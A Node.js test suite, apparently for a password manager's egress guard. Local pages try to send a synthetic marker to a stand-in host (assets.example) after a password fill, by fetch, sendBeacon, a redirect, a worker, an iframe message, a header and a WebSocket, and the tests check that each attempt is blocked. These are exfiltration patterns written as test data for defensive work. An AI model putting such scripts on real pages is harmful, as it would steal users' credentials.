import assert from 'node:assert/strict';
import {execFile, spawn} from 'node:child_process';
import {once} from 'node:events';
import {mkdtemp, readFile, rm} from 'node:fs/promises';
import {createServer} from 'node:https';
import {tmpdir} from 'node:os';
import {join} from 'node:path';
import {createInterface} from 'node:readline';
import {after, before, test} from 'node:test';
import {promisify} from 'node:util';
import {WebSocketServer} from '../../adapters/playwright/node_modules/ws/wrapper.mjs';

const PIN = 'orchard.example';
const ASSETS = 'assets.example';
const PRIVATE = 'internal.example';
const SAMPLE = 'Test-Quince-84';
const form = '<label>Password <input type="password"></label>';
let keys, scratch;

before(async () => {
  scratch = await mkdtemp(join(tmpdir(), 'vault-egress-fixture-'));
  const key = join(scratch, 'server.key'), cert = join(scratch, 'server.crt');
  await promisify(execFile)('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '1',
    '-subj', `/CN=${PIN}`, '-addext', `subjectAltName=DNS:${PIN},DNS:${ASSETS},DNS:${PRIVATE},IP:127.0.0.1`,
    '-keyout', key, '-out', cert]);
  keys = {key: await readFile(key), cert: await readFile(cert)};
});
after(async () => { if (scratch) await rm(scratch, {recursive: true, force: true}); });

async function serve(t, handler) {
  const server = createServer(keys, handler);
  server.listen(0, '127.0.0.1');
  await once(server, 'listening');
  t.after(() => { server.close(); server.closeAllConnections(); });
  return server;
}

const origin = (server, host) => `https://${host}:${server.address().port}`;
const html = (res, body) => res.writeHead(200, {'content-type': 'text/html'}).end(body);

async function signIn(t, address, path = '/') {
  const options = {ca: keys.cert.toString(), peers: [PIN, ASSETS]};
  const child = spawn(process.execPath, ['test/browser/egress_fixture.mjs', JSON.stringify(options)],
    {stdio: ['pipe', 'pipe', 'inherit']});
  const closed = once(child, 'close');
  const lines = createInterface({input: child.stdout})[Symbol.asyncIterator]();
  t.after(async () => { child.stdin.end(); await closed; });
  const ask = async (op, fields = {}) => {
    child.stdin.write(JSON.stringify({op, ...fields}) + '\n');
    const {value} = await lines.next();
    assert.ok(value, `expected an answer to ${op}`);
    return JSON.parse(value);
  };
  assert.equal((await ask('navigate', {pin: address, site: {path}})).origin, address);
  return ask;
}

async function fill(ask) {
  assert.equal((await ask('prepare', {on: 'Password', value: 'password'})).ready, true);
  assert.equal((await ask('fill', {value: SAMPLE})).ok, true);
}

// The script sends an explicit synthetic fixture marker, never reads a field.
// Each safe request on the same transport is the positive control.
const probe = (destination, channel, marker) => {
  const endpoint = `${destination}/${channel}`;
  const data = JSON.stringify(marker);
  if (channel === 'fetch') return `fetch('${endpoint}', {method:'POST', mode:'no-cors', body:${data}}).catch(() => {});`;
  if (channel === 'beacon') return `navigator.sendBeacon('${endpoint}', ${data});`;
  if (channel === 'redirect') return `fetch('/relay?sample=' + ${data}).catch(() => {});`;
  if (channel === 'worker') return `new Worker('/worker.js').postMessage(${data});`;
  if (channel === 'frame') return `document.querySelector('iframe').contentWindow.postMessage(${data}, location.origin);`;
  if (channel === 'header') return `fetch('${endpoint}', {headers:{'x-fixture':${data}}}).catch(() => {});`;
  if (channel === 'websocket') return `window.probe = ${data}; if (window.socket.readyState === 1) window.socket.send(window.probe);`;
};

for (const channel of ['fetch', 'beacon', 'redirect', 'worker', 'frame', 'header', 'websocket']) {
  test(`HTTPS egress checks ${channel} after a fill but still allows clean traffic`, {timeout: 20_000}, async t => {
    const received = [];
    const assets = await serve(t, async (req, res) => {
      let body = '';
      for await (const bytes of req) body += bytes;
      if (req.method !== 'OPTIONS') received.push(body || req.headers['x-fixture'] || new URL(req.url, 'https://test').searchParams.get('sample'));
      res.writeHead(200, {'access-control-allow-origin': '*', 'access-control-allow-headers': 'x-fixture'}).end();
    });
    const ws = new WebSocketServer({server: assets});
    ws.on('connection', socket => socket.on('message', data => received.push(data.toString())));
    t.after(() => { for (const socket of ws.clients) socket.terminate(); ws.close(); });
    const destination = origin(assets, ASSETS);
    const account = await serve(t, (req, res) => {
      const url = new URL(req.url, 'https://test');
      const sendFrom = `onmessage = event => fetch('${destination}/${channel}', {method:'POST', mode:'no-cors', body:event.data}).catch(() => {});`;
      if (url.pathname === '/relay') return res.writeHead(307, {location: destination + '/redirect' + url.search}).end();
      if (url.pathname === '/worker.js') return res.writeHead(200, {'content-type': 'text/javascript'}).end(sendFrom);
      if (url.pathname === '/frame') return html(res, `<script>${sendFrom}</script>`);
      const clean = probe(destination, channel, 'safe');
      const blocked = probe(destination, channel, SAMPLE.toUpperCase());
      const initialize = channel === 'websocket' ? `window.socket = new WebSocket('${destination.replace('https:', 'wss:')}');` : '';
      html(res, `${form}<button>Safe request</button><button>Blocked request</button>` +
        (channel === 'frame' ? '<iframe src="/frame"></iframe>' : '') + `<script>${initialize}
        const [safe, blocked] = document.querySelectorAll('button');
        safe.onclick = () => { ${clean} }; blocked.onclick = () => { ${blocked} };
      </script>`);
    });
    const ask = await signIn(t, origin(account, PIN));
    if (channel === 'websocket') {
      const controller = AbortSignal.timeout(3000);
      if (!ws.clients.size) await once(ws, 'connection', {signal: controller});
    }
    await fill(ask);
    await ask('click', {on: 'Safe request'});
    const attempt = await ask('click', {on: 'Blocked request'});
    assert.deepEqual(received, ['safe']);
    assert.deepEqual(attempt.blocked, [destination]);
    assert.equal((await ask('look')).blocked, undefined);
  });
}

test('resolved loopback cannot be used by a public site, but works as the exact pin', {timeout: 20_000}, async t => {
  let visits = 0;
  const internal = await serve(t, (_req, res) => { visits++; html(res, form); });
  const account = await serve(t, (_req, res) => html(res, `${form}<iframe src="${origin(internal, PRIVATE)}"></iframe>`));
  const ask = await signIn(t, origin(account, PIN));
  await fill(ask);
  assert.equal(visits, 0);
  const local = await signIn(t, origin(internal, PRIVATE));
  assert.equal(visits, 1);
  await fill(local);
});


test('a real unlisted HTTPS script can create the sign-in form', {timeout: 20_000}, async t => {
  const assets = await serve(t, (_req, res) => res.writeHead(200, {'content-type': 'text/javascript'})
    .end(`document.body.innerHTML = ${JSON.stringify(form)}`));
  const account = await serve(t, (_req, res) => html(res, `<script defer src="${origin(assets, ASSETS)}/form.js"></script>`));
  const ask = await signIn(t, origin(account, PIN));
  await fill(ask);
});

test('an encoded upload is refused after fill and a code in a JSON body is blocked', {timeout: 20_000}, async t => {
  const received = [];
  const assets = await serve(t, (req, res) => { received.push(req.url); res.end(); });
  const dest = origin(assets, ASSETS);
  const code = '652873';
  const account = await serve(t, (_req, res) => html(res, `
    <label>Verification code <input autocomplete="one-time-code"></label>
    <button onclick="upload()">Upload</button><button onclick="sendCode()">Continue</button>
    <script>
    const upload = () => fetch('${dest}/upload', {method: 'POST', body: new Uint8Array([255, 254])}).catch(() => {});
    const sendCode = () => fetch('${dest}/code', {method: 'POST', body: JSON.stringify({code: '${code}'})}).catch(() => {});
    </script>`));
  const ask = await signIn(t, origin(account, PIN));
  await ask('click', {on: 'Upload'});
  assert.equal((await ask('prepare', {on: 'Verification code', value: 'one-time-code'})).ready, true);
  assert.equal((await ask('fill', {value: code})).ok, true);
  await ask('click', {on: 'Upload'});
  const result = await ask('click', {on: 'Continue'});
  assert.deepEqual(result.blocked, [dest]);
  assert.deepEqual(received, ['/upload']);
});


test('a blocked origin is withheld when naming it would reveal a filled value', {timeout: 20_000}, async t => {
  const account = await serve(t, (_req, res) => html(res, `${form}<button>Continue</button>
    <script>document.querySelector('button').onclick = () =>
      fetch('https://${SAMPLE.toLowerCase()}.example/example').catch(() => {});</script>`));
  const ask = await signIn(t, origin(account, PIN));
  await fill(ask);
  assert.deepEqual(await ask('click', {on: 'Continue'}), {ok: true, label: 'Continue', blockedDestinationRedacted: true});
});
